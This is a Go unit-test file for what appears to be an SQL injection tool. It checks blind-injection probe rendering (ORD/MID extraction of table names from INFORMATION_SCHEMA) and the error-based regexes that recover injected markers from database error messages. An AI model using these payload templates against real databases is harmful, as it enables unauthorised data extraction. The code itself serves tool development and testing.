package payloads

import (
	"regexp"
	"strings"
	"testing"
)

// The search operators turn the template's "={char}" into their own comparison.
// Doing that on the *rendered* probe rewrites the first "=" in the whole string,
// which belongs to the extracted query, not to the comparison:
//
//	ORD(MID((SELECT ... WHERE(TABLE_SCHEMA>0x73686f70)LIMIT 0,1),1,1))=79
//	                                              ^^ corrupted here
//
// Every probe then reads false and each character resolves to the search floor.
func TestRenderProbeLHSSplitsOnTheTemplate(t *testing.T) {
	tmpl := "ORD(MID({query},{position},1))={char}"
	query := "(SELECT TABLE_NAME FROM(INFORMATION_SCHEMA.TABLES)WHERE(TABLE_SCHEMA=0x73686f70)LIMIT 0,1)"

	lhs := RenderProbeLHS(tmpl, query, 1)
	if strings.Contains(lhs, "TABLE_SCHEMA>") {
		t.Fatalf("the query's own '=' was rewritten: %q", lhs)
	}
	if !strings.Contains(lhs, "TABLE_SCHEMA=0x73686f70") {
		t.Fatalf("query not preserved: %q", lhs)
	}
	if strings.HasSuffix(lhs, "={char}") || strings.Contains(lhs, "{char}") {
		t.Fatalf("comparison not stripped: %q", lhs)
	}
	if want := "ORD(MID(" + query + ",1,1))"; lhs != want {
		t.Fatalf("got %q, want %q", lhs, want)
	}
}

// Go's regexp is RE2: it rejects the (?isx) flag and backreferences that the
// original Python patterns used. SearchRegex skips patterns that fail to
// compile, silently, so a broken pattern here is a technique that never works.
func TestErrorRegexesCompile(t *testing.T) {
	if len(Regex) == 0 {
		t.Fatal("no regexes loaded")
	}
	for name, pat := range Regex {
		if _, err := regexp.Compile(pat); err != nil {
			t.Errorf("regex %q does not compile: %v", name, err)
		}
	}
}

// The marker frame the payloads build has to be recoverable from the real error
// strings the engines emit.
func TestErrorRegexesMatchRealErrors(t *testing.T) {
	for _, tc := range []struct{ name, sample, want string }{
		{"generic", `invalid input syntax for type numeric: "r0oth3x49~PostgreSQL 16.14~END"`, "PostgreSQL 16.14"},
		{"generic_errors", `Malformed GTID set specification 'Injected~8.4.11~END'`, "8.4.11"},
		{"error_based", `Duplicate entry 'r0oth3x49~root@%~1' for key 'group_key'`, "root@%"},
	} {
		re := regexp.MustCompile(Regex[tc.name])
		m := re.FindStringSubmatch(tc.sample)
		if m == nil {
			t.Errorf("%s did not match its sample", tc.name)
			continue
		}
		var got string
		for i, n := range re.SubexpNames() {
			if n == "error_based_response" {
				got = m[i]
			}
		}
		if !strings.Contains(got, tc.want) {
			t.Errorf("%s captured %q, want it to contain %q", tc.name, got, tc.want)
		}
	}
}
